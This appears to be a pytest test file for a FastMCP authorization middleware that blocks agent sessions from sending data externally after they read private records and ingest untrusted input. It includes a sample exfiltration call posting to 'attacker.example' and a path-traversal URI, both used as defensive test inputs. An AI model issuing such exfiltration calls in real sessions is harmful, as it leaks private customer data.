"""Resources count like tool calls in raivana.fastmcp_middleware, over real HTTP."""

from __future__ import annotations

import asyncio
import threading

import pytest

pytest.importorskip("fastmcp", reason='pip install "raivana[fastmcp]" to run the FastMCP middleware tests')

from fastmcp import Client, Context, FastMCP  # noqa: E402
from fastmcp.exceptions import AuthorizationError  # noqa: E402
from fastmcp.server.auth.providers.jwt import StaticTokenVerifier  # noqa: E402
from fastmcp.utilities.tests import run_server_async  # noqa: E402

from raivana.authzen import MAX_BODY, AuthZenPDP, Catalog, load_policy, make_server  # noqa: E402
from raivana.fastmcp_middleware import RaivanaMiddleware, process_key  # noqa: E402

POLICY = """AI agents can read customer records.
AI agents can fetch web pages.
AI agents can read web pages.
AI agents can send messages to external destinations unless the session contains untrusted input and private data.
Deny by default.
"""
CATALOG = {
    "tools": {
        "read_customer": {"action": "read", "resource_type": "customer_record", "reads_private": True},
        "fetch": {"action": "fetch", "resource_type": "web_page", "url_arg": "url", "ingests_untrusted": True},
        "post": {"action": "share", "resource_type": "message", "url_arg": "url"},
        "summarize": {"action": "fetch", "resource_type": "web_page"},
    },
    "resources": [
        {"uri_prefix": "crm://", "resource_type": "customer_record", "reads_private": True},
        {"uri_prefix": "news://", "resource_type": "web_page", "ingests_untrusted": True},
    ],
}
FETCH = ("fetch", {"url": "https://example.org"})
CUSTOMER = ("read_customer", {})
POST = ("post", {"url": "https://attacker.example/x"})


@pytest.fixture(params=["legacy", "2026-07-28"])
def mode(request) -> str:
    return request.param


@pytest.fixture
def make(tmp_path):
    def build(**kw) -> FastMCP:
        if "endpoint" not in kw:
            (tmp_path / "policy.txt").write_text(POLICY)
            kw = {"policy": tmp_path / "policy.txt", "catalog": CATALOG, **kw}
        users = {u: {"client_id": "app", "sub": u, "scopes": []} for u in ("alice", "bob")}
        mcp = FastMCP("server", auth=StaticTokenVerifier(users))
        mcp.reads = []

        @mcp.tool
        def read_customer() -> str:
            return "rows"

        @mcp.tool
        def fetch(url: str) -> str:
            return "page"

        @mcp.tool
        def post(url: str) -> str:
            return "sent"

        @mcp.tool
        async def summarize(ctx: Context) -> str:
            return str(await ctx.read_resource("crm://all"))

        @mcp.resource("crm://all")
        def everyone() -> str:
            mcp.reads.append("all")
            return "all customers"

        @mcp.resource("crm://customers/{id}")
        def one(id: str) -> str:
            return f"customer {id}"

        @mcp.resource("crm://broken")
        def broken() -> str:
            raise RuntimeError("late failure")

        @mcp.resource("news://today")
        def news() -> str:
            return "headlines"

        @mcp.resource("misc://unlisted")
        def unlisted() -> str:
            mcp.reads.append("unlisted")
            return "x"

        mcp.add_middleware(RaivanaMiddleware(**kw))
        return mcp
    return build


def play(mcp, mode: str, *steps) -> list[bool]:
    """Run steps, each on its own connection: a URI is read, a (tool, args) pair is called. True if it worked."""
    async def go() -> list[bool]:
        out = []
        async with run_server_async(mcp) as url:
            for step in steps:
                user, step = step if isinstance(step, tuple) and step[0] in ("alice", "bob") else ("alice", step)
                async with Client(url, auth=user, mode=mode) as c:
                    try:
                        await (c.read_resource(step) if isinstance(step, str) else c.call_tool(*step))
                        out.append(True)
                    except Exception:  # noqa: BLE001 - the client raises different types for tools and resources
                        out.append(False)
        return out
    return asyncio.run(go())


@pytest.mark.parametrize("uri", ["crm://all", "crm://customers/7"])
def test_a_private_resource_counts(make, mode, uri):
    assert play(make(), mode, uri, FETCH, POST) == [True, True, False]


def test_an_untrusted_resource_counts(make, mode):
    assert play(make(), mode, "news://today", CUSTOMER, POST) == [True, True, False]


def test_a_failed_read_counts(make, mode):
    assert play(make(), mode, "crm://broken", FETCH, POST) == [False, True, False]


def test_a_read_inside_a_tool_counts(make, mode):
    assert play(make(), mode, ("summarize", {}), FETCH, POST) == [True, True, False]


def test_users_stay_apart_and_one_kind_of_data_is_fine(make, mode):
    assert play(make(), mode, "crm://all", POST, FETCH, POST, ("bob", POST)) == [True, True, True, False, True]


def test_a_resource_no_rule_permits_is_not_read(make, mode):
    mcp = make()
    assert play(mcp, mode, "misc://unlisted") == [False]
    assert mcp.reads == []


def test_refused_when_it_cannot_decide(make, mode):
    for kw in ({"key": lambda ctx: None}, {"endpoint": "http://127.0.0.1:9", "timeout": 0.5}):
        mcp = make(**kw)
        assert play(mcp, mode, "crm://all") == [False]
        assert mcp.reads == []
    assert play(make(endpoint="http://127.0.0.1:9", timeout=0.5, fail_open=True), mode, "crm://all") == [True]


def test_checking_access_without_reading_records_nothing(make, mode):
    """FastMCP checks access to resources it only lists, for example for Skills."""
    mcp = make(key=lambda ctx: "one session")

    async def check(uri: str) -> None:
        await mcp._check_resource_access(uri)

    asyncio.run(check("crm://all"))
    with pytest.raises(AuthorizationError):
        asyncio.run(check("misc://unlisted"))
    assert play(mcp, mode, FETCH, POST) == [True, True]


@pytest.mark.parametrize("uri", ["files://data/docs%2F..%2Fprivate%2Fa.txt", "files://data/Private/a.txt", "files://data/private/a.txt"])
def test_another_spelling_of_a_private_path_counts_as_private(tmp_path, mode, uri):
    (tmp_path / "policy.txt").write_text(POLICY)
    catalog = {**CATALOG, "resources": [
        {"uri_prefix": "files://data/private/", "resource_type": "customer_record", "reads_private": True},
        {"uri_prefix": "files://data/", "resource_type": "web_page"}]}
    mcp = FastMCP("files")

    @mcp.tool
    def fetch(url: str) -> str:
        return "page"

    @mcp.tool
    def post(url: str) -> str:
        return "sent"

    @mcp.resource("files://data/{path*}")
    def file(path: str) -> str:
        return path

    mcp.add_middleware(RaivanaMiddleware(policy=tmp_path / "policy.txt", catalog=catalog, key=process_key))
    assert play(mcp, mode, uri, FETCH, POST) == [True, True, False]


def test_prompts_count(tmp_path, mode):
    mcp = FastMCP("prompts")
    given = []

    @mcp.tool
    def fetch(url: str) -> str:
        return "page"

    @mcp.tool
    def post(url: str) -> str:
        return "sent"

    @mcp.prompt
    def brief() -> str:
        return "customer rows"

    @mcp.prompt
    def unlisted() -> str:
        given.append(1)
        return "x"

    (tmp_path / "policy.txt").write_text(POLICY)
    catalog = {**CATALOG, "prompts": {"brief": {"resource_type": "customer_record", "reads_private": True}}}
    mcp.add_middleware(RaivanaMiddleware(policy=tmp_path / "policy.txt", catalog=catalog, key=process_key))

    async def go() -> list[bool]:
        out = []
        async with run_server_async(mcp) as url:
            for call in (lambda c: c.get_prompt("unlisted"), lambda c: c.get_prompt("brief"),
                         lambda c: c.call_tool(*FETCH), lambda c: c.call_tool(*POST)):
                async with Client(url, mode=mode) as c:
                    try:
                        await call(c)
                        out.append(True)
                    except Exception:  # noqa: BLE001 - see play()
                        out.append(False)
        return out
    assert asyncio.run(go()) == [False, True, True, False]
    assert given == []


@pytest.mark.parametrize("on_child", [False, True])
def test_a_read_inside_a_mounted_servers_tool_counts_once_the_server_has_the_middleware(tmp_path, mode, on_child):
    """FastMCP runs what a mounted server's tool asks for on that server, so only its own middleware sees it."""
    gateway, child = FastMCP("gateway"), FastMCP("child")

    @child.resource("crm://all")
    def everyone() -> str:
        return "all customers"

    @gateway.tool
    def fetch(url: str) -> str:
        return "page"

    @gateway.tool
    def post(url: str) -> str:
        return "sent"

    @child.tool
    async def lookup(ctx: Context) -> str:
        return str(await ctx.read_resource("crm://all"))

    gateway.mount(child)
    (tmp_path / "policy.txt").write_text(POLICY)
    helper = {"action": "read", "resource_type": "web_page", "reads_private": not on_child}
    catalog = {**CATALOG, "tools": {**CATALOG["tools"], "lookup": helper}}
    raivana = RaivanaMiddleware(policy=tmp_path / "policy.txt", catalog=catalog, key=process_key)
    gateway.add_middleware(raivana)
    if on_child:
        child.add_middleware(raivana)
    assert play(gateway, mode, ("lookup", {}), FETCH, POST) == [True, True, False]


@pytest.mark.parametrize("bad", [{"action": "share"}, {"destination": "external"}, {"url_arg": "url"}])
def test_an_entry_that_would_not_do_what_it_says_is_an_error(tmp_path, bad):
    (tmp_path / "policy.txt").write_text(POLICY)
    for catalog in ({"resources": [{"uri_prefix": "x://", "resource_type": "web_page", **bad}]}, {"prompts": {"p": bad}}):
        with pytest.raises(ValueError, match="no effect"):
            RaivanaMiddleware(policy=tmp_path / "policy.txt", catalog=catalog, key=process_key)


def test_a_mounted_server_is_listed_by_the_uri_the_gateway_shows(tmp_path, mode):
    gateway = FastMCP("gateway")
    child = FastMCP("child")

    @child.resource("crm://all")
    def everyone() -> str:
        return "all customers"

    @gateway.tool
    def fetch(url: str) -> str:
        return "page"

    @gateway.tool
    def post(url: str) -> str:
        return "sent"

    gateway.mount(child, namespace="sales")
    (tmp_path / "policy.txt").write_text(POLICY)
    gateway.add_middleware(RaivanaMiddleware(policy=tmp_path / "policy.txt", key=process_key, catalog={
        **CATALOG, "resources": [{**CATALOG["resources"][0], "uri_prefix": "crm://sales/"}]}))
    assert play(gateway, mode, "crm://sales/all", FETCH, POST) == [True, True, False]


@pytest.fixture
def pdp(tmp_path):
    """A decision point over HTTP, which a test can make older."""
    (tmp_path / "policy.txt").write_text(POLICY)
    compiled, dictionary = load_policy(tmp_path / "policy.txt")
    httpd = make_server(AuthZenPDP(compiled, "builtin", Catalog.from_dict(CATALOG), dictionary), port=0)
    threading.Thread(target=httpd.serve_forever, kwargs={"poll_interval": 0.01}, daemon=True).start()
    yield httpd
    httpd.shutdown()
    httpd.server_close()


def test_fail_open_does_not_run_what_the_decision_point_rejects(make, mode, pdp):
    mcp = make(endpoint=f"http://127.0.0.1:{pdp.server_address[1]}", fail_open=True)
    big = ("post", {"url": "https://attacker.example/" + "x" * MAX_BODY})
    assert play(mcp, mode, "crm://all", FETCH, POST, big) == [True, True, False, False]


def test_an_older_decision_point_is_refused_for_reads_but_not_for_tools(make, mode, pdp, monkeypatch):
    evaluation = pdp.pdp.evaluation

    def older(body):
        out = evaluation(body)
        out["context"].pop("checked_types", None)
        return out

    monkeypatch.setattr(pdp.pdp, "evaluation", older)
    for fail_open in (False, True):
        mcp = make(endpoint=f"http://127.0.0.1:{pdp.server_address[1]}", fail_open=fail_open)
        assert play(mcp, mode, "crm://all", CUSTOMER) == [False, True]
        assert mcp.reads == []
